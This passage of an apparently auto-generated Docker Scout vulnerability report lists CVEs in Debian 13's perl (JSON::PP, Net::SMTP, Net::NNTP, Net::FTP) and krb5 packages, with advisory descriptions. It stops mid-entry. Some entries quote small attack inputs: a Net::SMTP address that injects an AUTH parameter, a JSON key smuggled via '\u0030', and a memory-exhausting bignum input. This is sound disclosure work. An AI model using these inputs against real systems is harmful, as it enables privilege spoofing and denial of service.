<details><summary>Description</summary>
<blockquote>

JSON::PP versions from 4.08 before 4.19 for Perl drop the digit 0 written as \u0030 from strings and object keys in decode.  decode appends the character for a \uXXXX escape only if that character is true in Perl. "0" is false, so \u0030 is skipped without an error. `["1\u0030"]` decodes to "1" instead of "10", and `{"role":"user","role\u0030":"admin"}` to the single key role with the value admin.  An attacker can craft JSON that passes a check made with another decoder and yields different values or keys when JSON::PP decodes it.

---
- libjson-pp-perl 4.19000-1
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159924)
https://lists.security.metacpan.org/cve-announce/msg/46118895/
https://github.com/makamaka/JSON-PP/commit/8aa3aa37c845da87a62d09bcaa016ae3441ce613 (4.19)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-160810?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--160810" src="https://img.shields.io/badge/CVE--2026--160810-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Net::SMTP versions before 3.19 for Perl allow ESMTP parameter injection via an envelope address containing >.  Methods such as mail and recipient put the address in angle brackets without checking it for >. The server reads whatever follows that character as ESMTP parameters. No line break is needed.  Example:    $smtp->mail('user@<!-- -->example.org> AUTH=<admin@<!-- -->example.org');   # MAIL FROM:<user@<!-- -->example.org> AUTH=<admin@<!-- -->example.org>  An attacker who supplies a sender or recipient address can set parameters that the application did not, such as AUTH to name another submitter or NOTIFY to suppress bounce messages.

---
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159926)
https://lists.security.metacpan.org/cve-announce/msg/46119685/
https://github.com/steve-m-hay/perl-libnet/commit/95901cad53bd9e9812f9ebefa0802b00a0ab87c8 (v3.19)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-160809?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--160809" src="https://img.shields.io/badge/CVE--2026--160809-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Net::NNTP versions from 3.03 before 3.19 for Perl continue in plaintext after a failed TLS handshake in new.  With the SSL option, new connects to the server and then starts TLS. If the handshake fails on the last host tried, new keeps the open socket and returns an unencrypted connection instead of an error. authinfo then sends the user name and password in plaintext.  A network attacker can make the handshake fail and answer in place of the server to obtain the credentials and to read or modify articles.

---
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159926)
https://lists.security.metacpan.org/cve-announce/msg/46119685/
https://github.com/steve-m-hay/perl-libnet/commit/d8aee46c020b5fb497b07f437ad819a775033443 (v3.19)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-160808?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--160808" src="https://img.shields.io/badge/CVE--2026--160808-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Net::FTP versions from 1.28 before 3.19 for Perl accept plaintext replies sent before the TLS handshake as TLS replies in starttls.  starttls does not discard replies received before the handshake, so later commands take them as their own. It also ignores a failure to turn on encryption for data connections.  A network attacker can append an error line to the server's plaintext reply to AUTH TLS. starttls then returns true but leaves data connections unencrypted, and login can return true without sending the password.

---
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159926)
https://lists.security.metacpan.org/cve-announce/msg/46119685/
https://github.com/steve-m-hay/perl-libnet/commit/73c12a844d33d58feb61bde9aa92bd879376e6ce (v3.19)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-140091?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--140091" src="https://img.shields.io/badge/CVE--2026--140091-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Net::FTP versions before 3.18 for Perl accept an active mode data connection from any peer.  In active mode the client listens on a port and uses the first connection that arrives for the transfer. It does not check that the connection comes from the FTP server.  A local user, or a remote host that can reach the port, can connect before the server does. They can then supply the contents of a downloaded file or receive an uploaded one.  Passive mode, the default since libnet 1.21, is not affected.

---
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159926)
https://lists.security.metacpan.org/cve-announce/msg/46119685/
https://github.com/steve-m-hay/perl-libnet/commit/bf71d9dbde01d489549d2a9cf679bfda71fe596e (v3.18)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-118864?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--118864" src="https://img.shields.io/badge/CVE--2026--118864-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

JSON::PP versions from 2.91_01 before 4.19 for Perl allow memory exhaustion by buffering input past max_size after a NUL byte in incr_parse.  incr_parse appends each chunk to its buffer and compares max_size with how far the parser has progressed, not with the buffer length. A NUL byte inside an array or object stops the parser without an error, so the input after it is buffered but does not count towards max_size.  A peer streaming data to an incr_parse consumer can exhaust process memory regardless of max_size.

---
- libjson-pp-perl 4.19000-1
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159924)
https://lists.security.metacpan.org/cve-announce/msg/46118895/
https://github.com/makamaka/JSON-PP/commit/75ae69ab463315708360403fb2108fe6e9239758 (4.19)
https://github.com/makamaka/JSON-PP/commit/5c2484e8b3dde12537e43104075f8d887413e953 (4.19)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-118863?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--118863" src="https://img.shields.io/badge/CVE--2026--118863-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

JSON::PP versions from 4.07 before 4.19 for Perl allow quadratic CPU use on non-ASCII text in decode and incr_parse.  For every non-ASCII character in a string, decode copies the rest of the input to check that the character is valid UTF-8. With utf8 disabled, incr_parse converts the whole remaining buffer to and from UTF-8 for each value it returns. In both cases, doubling the input quadruples the work.  incr_parse is affected from version 4.07, and decode and decode_json from version 4.08.  An attacker can tie up the process for seconds of CPU time with less than a megabyte of non-ASCII JSON.

---
- libjson-pp-perl 4.19000-1
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159924)
https://lists.security.metacpan.org/cve-announce/msg/46118895/
https://github.com/makamaka/JSON-PP/commit/0e03070ad3de39e92b4ed51c3c956564105b5a51 (4.19)
https://github.com/makamaka/JSON-PP/commit/5643798abf28a31684eecb5be0730eaba83a2564 (4.19)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-118862?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--118862" src="https://img.shields.io/badge/CVE--2026--118862-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

JSON::PP versions from 3.99_01 before 4.19 for Perl allow memory exhaustion via nested tagged values under allow_tags in decode.  With allow_tags, "(" starts a tagged value. Its tag and value are decoded recursively, and each can start another tagged value. Unlike arrays and objects, this nesting is not counted against max_depth.  An attacker can exhaust process memory with a run of "(" bytes, each costing more than 1 KB, regardless of max_depth.

---
- libjson-pp-perl 4.19000-1
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159924)
https://lists.security.metacpan.org/cve-announce/msg/46118895/
https://github.com/makamaka/JSON-PP/commit/f7e48c4493599cd035afee38ef2909130e3accd1 (4.19)
https://github.com/makamaka/JSON-PP/commit/dc8463bbc64bafa894be3776df9eb9a5455f6695 (4.19)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-118861?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--118861" src="https://img.shields.io/badge/CVE--2026--118861-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

JSON::PP versions before 4.19 for Perl allow memory exhaustion by encoding exponent notation as full decimal digits under allow_bignum.  With allow_bignum, a JSON number with a fraction or exponent decodes to a Math::BigFloat, which stores the exponent separately and so decodes cheaply. encode writes it in plain decimal form with one digit per unit of exponent. Nothing bounds the exponent, so the 12-byte text [1e10000000] encodes to 10 MB.  Untrusted JSON decoded with allow_bignum and encoded again can exhaust memory.

---
- libjson-pp-perl 4.19000-1
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159924)
https://lists.security.metacpan.org/cve-announce/msg/46118895/
https://github.com/makamaka/JSON-PP/commit/855fa25d7d80a393c5d9b07be23db2c772d8e306 (4.19)

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-118860?s=debian&n=perl&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="unspecified : CVE--2026--118860" src="https://img.shields.io/badge/CVE--2026--118860-lightgrey?label=unspecified%20&labelColor=lightgrey"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

JSON::PP versions from 3.99_01 before 4.19 for Perl let input chunking change the decoded value of top-level numbers in incr_parse.  allow_nonref is enabled by default and incr_parse inherits it. A top-level number has no closing delimiter, and the incremental parser returns it as soon as the buffered input ends. The bytes 12 decode as one value when read together, but as 1 and then 2 when split across two reads.  A peer that can influence read boundaries can change how many values a stream consumer decodes and what they are.

---
- perl <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1159924)
- libjson-pp-perl 4.19000-1
https://lists.security.metacpan.org/cve-announce/msg/46118895/
https://github.com/makamaka/JSON-PP/commit/9ff25d5b9aef56b42299c746c623b05b8952ab80 (4.19)

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 4" src="https://img.shields.io/badge/H-4-e25d68"/> <img alt="medium: 4" src="https://img.shields.io/badge/M-4-fbb552"/> <img alt="low: 3" src="https://img.shields.io/badge/L-3-fce1a9"/> <!-- unspecified: 0 --><strong>libkrb5support0</strong> <code>1.21.3-5+deb13u2</code> (deb)</summary>

<small><code>pkg:deb/debian/libkrb5support0@1.21.3-5%2Bdeb13u2?arch=amd64&distro=debian-13.8&upstream=krb5</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-144714?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144714" src="https://img.shields.io/badge/CVE--2026--144714-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.743%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>57th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) before 1.22.4, an authenticated attacker can exhaust the memory resources of a KDC via a single request, due to quadratic memory consumption in the process of looking for an alternate cross-realm TGS principal.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-137717?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--137717" src="https://img.shields.io/badge/CVE--2026--137717-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.776%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>58th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.10 through 1.22.x before 1.22.4, an unauthenticated attacker can crash the KDC by exhausting its stack, by using many padata elements in an AS-REQ.

---
- krb5 1.22.1-2

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144713?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144713" src="https://img.shields.io/badge/CVE--2026--144713-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.415%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>37th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.8 through 1.22.x before 1.22.4, an attacker with control of a Kerberos realm connected to the local realm can issue tickets whose clients improperly match rule-based auth_to_local configuration directives intended to match principals in other realms.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144715?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144715" src="https://img.shields.io/badge/CVE--2026--144715-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.579%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>49th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In KDB in MIT krb5 (aka Kerberos 5) before 1.22.4, an attacker can possibly cause KDC or kadmind memory corruption when a database entry contains an oversized long-term key (which might exist if the set-key privilege were used to created it).

---
- krb5 <unfixed>
https://bugzilla.redhat.com/show_bug.cgi?id=2601850

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144716?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--144716" src="https://img.shields.io/badge/CVE--2026--144716-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.476%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>42nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.7 through 1.22.x before 1.22.4, an attacker in possession of a two-component principal whose first component is a left substring of "kiprop" can authenticate to kadmind's iprop service as any client principal and obtain access to Kerberos database contents, including key data encrypted in the database master key.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-138338?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--138338" src="https://img.shields.io/badge/CVE--2026--138338-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.464%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>41st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.8 through 1.22.x before 1.22.4, an attacker can circumvent the account lockout system by sending multiple pa-data elements in an AS-REQ.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-131918?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--131918" src="https://img.shields.io/badge/CVE--2026--131918-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.338%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>28th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) before 1.22.4, the KDC skips the TGS authenticator checksum validation if the request cannot be decoded by the KDC's simple ASN.1 DER decoder. Using this flaw, an attacker who records a TGS request can cause the KDC to issue tickets with parameters of the attacker's choosing for the next few minutes. The attacker will not obtain the issued tickets' session keys, and thus cannot authenticate to application servers using them. An attacker could use this vulnerability to falsify messages in the KDC log. An attacker with privileges under the traditional S4U2Proxy authorization model, but not the ok-to-auth-as-delegate privilege, could use this attack to create false evidence tickets.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-131917?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--131917" src="https://img.shields.io/badge/CVE--2026--131917-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.610%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>51st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

MIT krb5 (aka Kerberos 5) before 1.22.4 is vulnerable to a ping-pong denial of service attack against kadmind via the password-change service.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2024-26461?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2024--26461" src="https://img.shields.io/badge/CVE--2024--26461-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>1.128%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>68th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Kerberos 5 (aka krb5) 1.21.2 contains a memory leak vulnerability in /krb5/src/lib/gssapi/krb5/k5sealv3.c.

---
- krb5 1.22.1-2 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1098754; unimportant)
https://github.com/LuMingYinDetect/krb5_defects/blob/main/krb5_detect_2.md
Fixed by: https://github.com/krb5/krb5/commit/c5f9c816107f70139de11b38aa02db2f1774ee0d (krb5-1.22-beta1)
Codepath cannot be triggered via API calls, negligible security impact
https://mailman.mit.edu/pipermail/kerberos/2024-March/023095.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2024-26458?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2024--26458" src="https://img.shields.io/badge/CVE--2024--26458-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.808%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>59th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

Kerberos 5 (aka krb5) 1.21.2 contains a memory leak in /krb5/src/lib/rpc/pmap_rmt.c.

---
- krb5 1.22.1-2 (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1098754; unimportant)
https://github.com/LuMingYinDetect/krb5_defects/blob/main/krb5_detect_1.md
Fixed by: https://github.com/krb5/krb5/commit/c5f9c816107f70139de11b38aa02db2f1774ee0d (krb5-1.22-beta1)
Unused codepath, negligible security impact
https://mailman.mit.edu/pipermail/kerberos/2024-March/023095.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2018-5709?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="low : CVE--2018--5709" src="https://img.shields.io/badge/CVE--2018--5709-lightgrey?label=low%20&labelColor=fce1a9"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>2.049%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>82nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

An issue was discovered in MIT Kerberos 5 (aka krb5) through 1.16. There is a variable "dbentry->n_key_data" in kadmin/dbutil/dump.c that can store 16-bit data but unknowingly the developer has assigned a "u4" variable to it, which is for 32-bit data. An attacker can use this vulnerability to affect other artifacts of the database as we know that a Kerberos database dump file contains trusted data.

---
- krb5 <unfixed> (unimportant; bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=889684)
https://github.com/poojamnit/Kerberos-V5-1.16-Vulnerabilities/tree/master/Integer%20Overflow
non-issue, codepath is only run on trusted input, potential integer
overflow is non-issue

</blockquote>
</details>
</details></td></tr>

<tr><td valign="top">
<details><summary><img alt="critical: 0" src="https://img.shields.io/badge/C-0-lightgrey"/> <img alt="high: 4" src="https://img.shields.io/badge/H-4-e25d68"/> <img alt="medium: 4" src="https://img.shields.io/badge/M-4-fbb552"/> <img alt="low: 3" src="https://img.shields.io/badge/L-3-fce1a9"/> <!-- unspecified: 0 --><strong>libkrb5-3</strong> <code>1.21.3-5+deb13u2</code> (deb)</summary>

<small><code>pkg:deb/debian/libkrb5-3@1.21.3-5%2Bdeb13u2?arch=amd64&distro=debian-13.8&upstream=krb5</code></small><br/>
<a href="https://scout.docker.com/v/CVE-2026-144714?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144714" src="https://img.shields.io/badge/CVE--2026--144714-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.743%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>57th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) before 1.22.4, an authenticated attacker can exhaust the memory resources of a KDC via a single request, due to quadratic memory consumption in the process of looking for an alternate cross-realm TGS principal.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-137717?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--137717" src="https://img.shields.io/badge/CVE--2026--137717-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.776%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>58th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.10 through 1.22.x before 1.22.4, an unauthenticated attacker can crash the KDC by exhausting its stack, by using many padata elements in an AS-REQ.

---
- krb5 1.22.1-2

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144713?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144713" src="https://img.shields.io/badge/CVE--2026--144713-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.415%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>37th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.8 through 1.22.x before 1.22.4, an attacker with control of a Kerberos realm connected to the local realm can issue tickets whose clients improperly match rule-based auth_to_local configuration directives intended to match principals in other realms.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144715?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="high : CVE--2026--144715" src="https://img.shields.io/badge/CVE--2026--144715-lightgrey?label=high%20&labelColor=e25d68"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.579%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>49th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In KDB in MIT krb5 (aka Kerberos 5) before 1.22.4, an attacker can possibly cause KDC or kadmind memory corruption when a database entry contains an oversized long-term key (which might exist if the set-key privilege were used to created it).

---
- krb5 <unfixed>
https://bugzilla.redhat.com/show_bug.cgi?id=2601850

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-144716?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--144716" src="https://img.shields.io/badge/CVE--2026--144716-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.476%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>42nd percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.7 through 1.22.x before 1.22.4, an attacker in possession of a two-component principal whose first component is a left substring of "kiprop" can authenticate to kadmind's iprop service as any client principal and obtain access to Kerberos database contents, including key data encrypted in the database master key.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-138338?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--138338" src="https://img.shields.io/badge/CVE--2026--138338-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.464%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>41st percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

In MIT krb5 (aka Kerberos 5) 1.8 through 1.22.x before 1.22.4, an attacker can circumvent the account lockout system by sending multiple pa-data elements in an AS-REQ.

---
- krb5 <unfixed> (bug https://bugs.debian.org/cgi-bin/bugreport.cgi?bug=1157658)
https://mailman.mit.edu/pipermail/kerberos-announce/2026q4/000214.html

</blockquote>
</details>

<a href="https://scout.docker.com/v/CVE-2026-131918?s=debian&n=krb5&ns=debian&t=deb&osn=debian&osv=13&vr=%3E0"><img alt="medium : CVE--2026--131918" src="https://img.shields.io/badge/CVE--2026--131918-lightgrey?label=medium%20&labelColor=fbb552"/></a> 

<table>
<tr><td>Affected range</td><td><code>>0</code></td></tr>
<tr><td>Fixed version</td><td><strong>Not Fixed</strong></td></tr>
<tr><td>EPSS Score</td><td><code>0.338%</code></td></tr>
<tr><td>EPSS Percentile</td><td><code>28th percentile</code></td></tr>
</table>

<details><summary>Description</summary>
<blockquote>

